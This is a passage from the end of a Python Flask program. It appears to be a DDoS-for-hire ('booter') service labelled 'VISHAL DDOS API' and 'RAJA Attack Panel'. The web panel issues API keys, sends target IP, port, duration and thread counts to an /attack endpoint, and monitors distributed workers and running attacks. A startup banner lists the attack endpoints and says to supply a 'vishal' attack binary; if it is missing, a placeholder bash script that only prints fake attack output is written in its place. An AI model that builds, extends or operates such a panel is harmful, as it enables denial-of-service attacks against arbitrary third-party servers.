                                `INSTANT (${{workerCount}} workers active)`;
                        }}
                    }});
            }}
            
            function startActivityUpdates() {{
                // Update stats every 3 seconds
                setInterval(() => {{
                    if (currentTab === 'dashboard') {{
                        loadDashboardStats();
                    }}
                }}, 3000);
                
                // Simulate activity (in real app, this would come from server events)
                setInterval(() => {{
                    const activities = [
                        'System check: All workers active',
                        'Checking attack queue...',
                        'Monitoring network traffic',
                        'Updating worker statistics',
                        'Verifying API connections'
                    ];
                    const randomActivity = activities[Math.floor(Math.random() * activities.length)];
                    addToLog(randomActivity, 'info');
                }}, 10000);
            }}
            
            function registerUser() {{
                const username = document.getElementById('username').value;
                if (!username) {{
                    alert('Please enter a username');
                    return;
                }}
                
                fetch(`/register?username=${{username}}`)
                    .then(r => r.json())
                    .then(data => {{
                        const result = document.getElementById('registerResult');
                        if (data.status === 'success') {{
                            result.innerHTML = `
                                <h3>✅ API KEY GENERATED</h3>
                                <p><strong>Username:</strong> ${{data.username}}</p>
                                <p><strong>API Key:</strong> <span style="color:#ffcc00">${{data.api_key}}</span></p>
                                <p><strong>Usage Example:</strong></p>
                                <div style="background:#000;padding:10px;border-radius:5px;margin:10px 0;">
                                    curl "${{data.usage_example}}"
                                </div>
                                <button onclick="copyToClipboard('${{data.api_key}}')">📋 Copy API Key</button>
                                <button onclick="copyToClipboard('${{data.usage_example}}')">📋 Copy cURL Command</button>
                            `;
                            // Auto-fill the API key in attack form
                            document.getElementById('apiKey').value = data.api_key;
                            document.getElementById('quickApiKey').value = data.api_key;
                            
                            addToLog(`New user registered: ${{username}}`, 'success');
                        }} else {{
                            result.innerHTML = `<p style="color:red;">❌ Error: ${{data.message}}</p>`;
                            addToLog(`Registration failed: ${{data.message}}`, 'error');
                        }}
                    }})
                    .catch(error => {{
                        document.getElementById('registerResult').innerHTML = 
                            `<p style="color:red;">❌ Network error: ${{error}}</p>`;
                        addToLog(`Network error during registration`, 'error');
                    }});
            }}
            
            function launchAttack() {{
                const apiKey = document.getElementById('apiKey').value;
                const targetIp = document.getElementById('targetIp').value;
                const targetPort = document.getElementById('targetPort').value;
                const duration = document.getElementById('duration').value;
                const threads = document.getElementById('threads').value;
                
                if (!apiKey || !targetIp || !targetPort) {{
                    alert('Please fill all required fields');
                    return;
                }}
                
                addToLog(`Launching attack: ${{targetIp}}:${{targetPort}} for ${{duration}}s with ${{threads}} threads`, 'info');
                
                fetch(`/attack?ip=${{targetIp}}&port=${{targetPort}}&time=${{duration}}&threads=${{threads}}&api_key=${{apiKey}}`)
                    .then(r => r.json())
                    .then(data => {{
                        const result = document.getElementById('attackResult');
                        if (data.status === 'success' || data.status === 'queued') {{
                            const statusClass = data.status === 'success' ? 'status-running' : 'status-pending';
                            result.innerHTML = `
                                <h3>✅ ATTACK ${{data.status.toUpperCase()}}!</h3>
                                <p><strong>Attack ID:</strong> <span class="${{statusClass}}">${{data.attack_id}}</span></p>
                                <p><strong>Target:</strong> ${{data.target}}</p>
                                <p><strong>Duration:</strong> ${{data.duration}} seconds</p>
                                <p><strong>Workers:</strong> ${{data.workers_allocated || data.threads}} threads</p>
                                <p><strong>Mode:</strong> ${{data.execution_mode || 'IMMEDIATE'}}</p>
                                ${{data.pid ? `<p><strong>Process ID:</strong> ${{data.pid}}</p>` : ''}}
                                <p><strong>Status URL:</strong> <a href="/status?attack_id=${{data.attack_id}}" target="_blank">Click to monitor</a></p>
                                <button onclick="copyToClipboard('${{data.attack_id}}')">📋 Copy Attack ID</button>
                            `;
                            
                            addToLog(`Attack launched: ${{data.attack_id}} against ${{data.target}}`, 'success');
                            
                            // Auto-switch to status tab to see the attack
                            setTimeout(() => {{
                                switchTab('status');
                                loadAttackStatus();
                            }}, 1000);
                        }} else {{
                            result.innerHTML = `<p style="color:red;">❌ Error: ${{data.message}}</p>`;
                            addToLog(`Attack failed: ${{data.message}}`, 'error');
                        }}
                    }})
                    .catch(error => {{
                        result.innerHTML = `<p style="color:red;">❌ Network error: ${{error}}</p>`;
                        addToLog(`Network error during attack launch`, 'error');
                    }});
            }}
            
            function quickAttack() {{
                const apiKey = document.getElementById('quickApiKey').value;
                const target = document.getElementById('quickTarget').value;
                const duration = document.getElementById('quickTime').value;
                const threads = document.getElementById('quickThreads').value;
                
                if (!apiKey || !target) {{
                    alert('Please enter API key and target');
                    return;
                }}
                
                // Parse target (format: IP:PORT)
                let [targetIp, targetPort] = target.split(':');
                if (!targetPort) targetPort = '80';
                
                // Use the main launch function
                document.getElementById('apiKey').value = apiKey;
                document.getElementById('targetIp').value = targetIp;
                document.getElementById('targetPort').value = targetPort;
                document.getElementById('duration').value = duration;
                document.getElementById('threads').value = threads;
                
                launchAttack();
            }}
            
            function loadAttackStatus() {{
                fetch('/status')
                    .then(r => r.json())
                    .then(data => {{
                        const result = document.getElementById('statusResult');
                        if (data.total_attacks > 0) {{
                            let html = `<h3>Active Attacks: ${{data.total_attacks}} (Running: ${{data.running_attacks}}, Pending: ${{data.pending_attacks}})</h3>`;
                            html += `<table class="attack-table">
                                <thead>
                                    <tr>
                                        <th>Attack ID</th>
                                        <th>Target</th>
                                        <th>Status</th>
                                        <th>Workers</th>
                                        <th>Duration</th>
                                        <th>User</th>
                                        <th>Started</th>
                                        <th>Actions</th>
                                    </tr>
                                </thead>
                                <tbody>`;
                            
                            data.attacks.forEach(attack => {{
                                const statusClass = `status-${{attack.status}}`;
                                const shortId = attack.attack_id.length > 12 ? attack.attack_id.substring(0, 12) + '...' : attack.attack_id;
                                const shortUser = attack.username.length > 8 ? attack.username.substring(0, 8) + '...' : attack.username;
                                const startTime = attack.started ? attack.started.substring(11, 19) : 'N/A';
                                
                                html += `
                                    <tr>
                                        <td title="${{attack.attack_id}}"><code>${{shortId}}</code></td>
                                        <td>${{attack.target}}</td>
                                        <td class="${{statusClass}}">${{attack.status.toUpperCase()}}</td>
                                        <td>${{attack.workers}}</td>
                                        <td>${{attack.duration}}s</td>
                                        <td>${{shortUser}}</td>
                                        <td>${{startTime}}</td>
                                        <td>
                                            <button onclick="viewAttackDetails('${{attack.attack_id}}')" style="padding:5px 10px;font-size:12px;">🔍 Details</button>
                                        </td>
                                    </tr>
                                `;
                            }});
                            
                            html += `</tbody></table>`;
                            result.innerHTML = html;
                        }} else {{
                            result.innerHTML = '<div class="result-box"><p>No active attacks found.</p></div>';
                        }}
                    }});
            }}
            
            function loadAllAttacks() {{
                fetch('/status?detailed=true')
                    .then(r => r.json())
                    .then(data => {{
                        // Similar to loadAttackStatus but with more details
                        loadAttackStatus();
                        addToLog('Loaded detailed attack list', 'info');
                    }});
            }}
            
            function searchAttack() {{
                const attackId = document.getElementById('searchAttackId').value;
                if (!attackId) {{
                    alert('Please enter an Attack ID');
                    return;
                }}
                
                fetch(`/status?attack_id=${{attackId}}`)
                    .then(r => {{
                        if (!r.ok) throw new Error('Attack not found');
                        return r.json();
                    }})
                    .then(data => {{
                        const result = document.getElementById('statusResult');
                        result.innerHTML = `
                            <div class="result-box">
                                <h3>🔍 ATTACK DETAILS</h3>
                                <p><strong>Attack ID:</strong> ${{data.attack_id}}</p>
                                <p><strong>Target:</strong> ${{data.target}}</p>
                                <p><strong>Status:</strong> <span class="status-${{data.status}}">${{data.status.toUpperCase()}}</span></p>
                                <p><strong>Duration:</strong> ${{data.duration}} seconds</p>
                                <p><strong>Workers:</strong> ${{data.workers}} threads</p>
                                <p><strong>Username:</strong> ${{data.username}}</p>
                                <p><strong>Started:</strong> ${{data.started}}</p>
                                ${{data.ended ? `<p><strong>Ended:</strong> ${{data.ended}}</p>` : ''}}
                                ${{data.pid && data.pid !== 'hidden' ? `<p><strong>Process ID:</strong> ${{data.pid}}</p>` : ''}}
                                <button onclick="copyToClipboard('${{data.attack_id}}')">📋 Copy Attack ID</button>
                            </div>
                        `;
                    }})
                    .catch(error => {{
                        document.getElementById('statusResult').innerHTML = 
                            `<div class="result-box" style="border-color:red;"><p style="color:red;">❌ ${{error.message}}</p></div>`;
                    }});
            }}
            
            function viewAttackDetails(attackId) {{
                document.getElementById('searchAttackId').value = attackId;
                searchAttack();
            }}
            
            function loadWorkerStats() {{
                fetch('/workers')
                    .then(r => r.json())
                    .then(data => {{
                        const statsDiv = document.getElementById('workerStatsDisplay');
                        const detailsDiv = document.getElementById('workerDetails');
                        
                        if (data.status === 'success') {{
                            const ws = data.workers;
                            
                            // Stats display
                            statsDiv.innerHTML = `
                                <div class="stats-grid">
                                    <div class="stat-card">
                                        <div class="stat-value">${{ws.active_workers || 0}}</div>
                                        <div class="stat-label">ACTIVE WORKERS</div>
                                    </div>
                                    <div class="stat-card">
                                        <div class="stat-value">${{ws.system_workers || 0}}</div>
                                        <div class="stat-label">SYSTEM PROCESSES</div>
                                    </div>
                                    <div class="stat-card">
                                        <div class="stat-value">${{ws.registered_workers || 0}}</div>
                                        <div class="stat-label">REGISTERED WORKERS</div>
                                    </div>
                                    <div class="stat-card">
                                        <div class="stat-value">${{ws.total_active_attacks || 0}}</div>
                                        <div class="stat-label">ACTIVE ATTACKS</div>
                                    </div>
                                </div>
                            `;
                            
                            // Worker details
                            let detailsHtml = `<h3>👥 Registered Workers</h3>`;
                            
                            if (data.registered_workers_list && data.registered_workers_list.length > 0) {{
                                detailsHtml += `<table class="attack-table">
                                    <thead>
                                        <tr>
                                            <th>Worker ID</th>
                                            <th>IP Address</th>
                                            <th>Last Seen</th>
                                            <th>Age (seconds)</th>
                                        </tr>
                                    </thead>
                                    <tbody>`;
                                
                                data.registered_workers_list.forEach(worker => {{
                                    const ageColor = worker.age > 20 ? 'color:red;' : (worker.age > 10 ? 'color:orange;' : 'color:green;');
                                    detailsHtml += `
                                        <tr>
                                            <td><code>${{worker.id}}</code></td>
                                            <td>${{worker.ip}}</td>
                                            <td>${{worker.last_seen}}</td>
                                            <td style="${{ageColor}}">${{worker.age}}s</td>
                                        </tr>
                                    `;
                                }});
                                
                                detailsHtml += `</tbody></table>`;
                            }} else {{
                                detailsHtml += `<div class="result-box"><p>No workers currently registered.</p></div>`;
                            }}
                            
                            // Add attack breakdown
                            if (Object.keys(ws.workers_by_attack).length > 0) {{
                                detailsHtml += `<h3>📊 Worker Breakdown by Attack</h3>`;
                                detailsHtml += `<table class="attack-table">
                                    <thead>
                                        <tr>
                                            <th>Attack ID</th>
                                            <th>Target</th>
                                            <th>Workers</th>
                                            <th>User</th>
                                            <th>Started</th>
                                        </tr>
                                    </thead>
                                    <tbody>`;
                                
                                for (const [attackId, info] of Object.entries(ws.workers_by_attack)) {{
                                    const shortId = attackId.length > 10 ? attackId.substring(0, 10) + '...' : attackId;
                                    const shortUser = info.username.length > 8 ? info.username.substring(0, 8) + '...' : info.username;
                                    const startTime = info.started ? info.started.substring(11, 19) : 'N/A';
                                    
                                    detailsHtml += `
                                        <tr>
                                            <td title="${{attackId}}"><code>${{shortId}}</code></td>
                                            <td>${{info.target}}</td>
                                            <td>${{info.workers}}</td>
                                            <td>${{shortUser}}</td>
                                            <td>${{startTime}}</td>
                                        </tr>
                                    `;
                                }}
                                
                                detailsHtml += `</tbody></table>`;
                            }}
                            
                            detailsDiv.innerHTML = detailsHtml;
                        }}
                    }});
            }}
            
            function copyToClipboard(text) {{
                navigator.clipboard.writeText(text).then(() => {{
                    alert('Copied to clipboard!');
                }});
            }}
            
            // Initialize on page load
            document.addEventListener('DOMContentLoaded', function() {{
                loadDashboardStats();
                loadAttackStatus();
                startActivityUpdates();
                
                // Add welcome message
                addToLog('RAJA Attack Panel initialized', 'success');
                addToLog('Ready to launch instant attacks', 'info');
            }});
        </script>
    </body>
    </html>
    """
    
    return html

# ============ MAIN ============
if __name__ == "__main__":
    # Install psutil if not available
    try:
        import psutil
    except ImportError:
        print("Installing psutil module...")
        subprocess.check_call(["pip3", "install", "psutil"])
        import psutil
    
    # Start worker monitoring thread
    worker_thread = threading.Thread(target=update_worker_stats, daemon=True)
    worker_thread.start()
    
    # Display banner
    print(f"""
{'='*80}
🔥 VISHAL DDOS API - SERVER: {SERVER_IP}:{CONFIG['port']}
⚡ INSTANT ATTACK EXECUTION MODE
{'='*80}

✅ SERVER URL: http://{SERVER_IP}:{CONFIG['port']}
✅ WEB INTERFACE: http://{SERVER_IP}:{CONFIG['port']}/web
✅ WORKER MONITOR: http://{SERVER_IP}:{CONFIG['port']}/workers

📋 FEATURES:
• Instant attack execution (no delay)
• Real-time worker tracking
• Web interface with live updates
• API key authentication
• Attack status monitoring

⚡ INSTANT MODE:
• Attacks start immediately when received
• No waiting for worker polling
• Direct process execution
• Real-time status updates

📊 ENDPOINTS:
1. Register:    http://{SERVER_IP}:{CONFIG['port']}/register?username=yourname
2. Attack:      http://{SERVER_IP}:{CONFIG['port']}/attack?ip=TARGET&port=PORT&time=TIME&threads=THREADS&api_key=YOUR_KEY
3. Status:      http://{SERVER_IP}:{CONFIG['port']}/status
4. Workers:     http://{SERVER_IP}:{CONFIG['port']}/workers
5. Web Panel:   http://{SERVER_IP}:{CONFIG['port']}/web

🤖 WORKER COMPATIBILITY:
• worker.py can still connect for distributed attacks
• Worker endpoint: /worker/attacks
• Workers auto-register and track

⚠️  REQUIREMENTS:
• Place 'vishal' binary in current directory
• Make executable: chmod +x vishal
• Python 3.6+ with Flask and psutil

{'='*80}
🚀 Starting API on port {CONFIG['port']}...
⏰ {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
    """)
    
    # Check requirements
    if not os.path.exists(CONFIG['vishal_binary']):
        print(f"⚠️  WARNING: {CONFIG['vishal_binary']} not found!")
        print("   Creating placeholder binary for testing...")
        
        with open(CONFIG['vishal_binary'], 'w') as f:
            f.write('''#!/bin/bash
echo "⚡ VISHAL DDOS TOOL - INSTANT MODE"
echo "Target: $1:$2"
echo "Duration: $3 seconds"
echo "Threads: $4"
echo "Starting $4 worker threads..."
for i in $(seq 1 $4); do
    echo "[Worker $i/$4] Attacking $1:$2"
done
for i in $(seq 1 $3); do
    echo "[$i/$3] Attack in progress with $4 workers"
    sleep 1
done
echo "✅ Attack completed successfully!"
exit 0
''')
        
        os.chmod(CONFIG['vishal_binary'], 0o755)
        print(f"✅ Created placeholder {CONFIG['vishal_binary']}")
    
    # Initialize API keys file if not exists
    if not os.path.exists(CONFIG['api_keys_file']):
        save_api_keys({})
        print(f"✅ Created {CONFIG['api_keys_file']}")
    
    # Initialize workers file if not exists
    if not os.path.exists(CONFIG['workers_file']):
        with open(CONFIG['workers_file'], 'w') as f:
            json.dump({}, f)
        print(f"✅ Created {CONFIG['workers_file']}")
    
    # Start server
    print(f"\n🌐 Server starting...")
    print(f"📡 Access at: http://{SERVER_IP}:{CONFIG['port']}")
    print(f"🖥️  Web Panel: http://{SERVER_IP}:{CONFIG['port']}/web")
    print(f"{'='*80}\n")
    
    app.run(
        host=CONFIG['host'],
        port=CONFIG['port'],
        debug=False,
        threaded=True
    )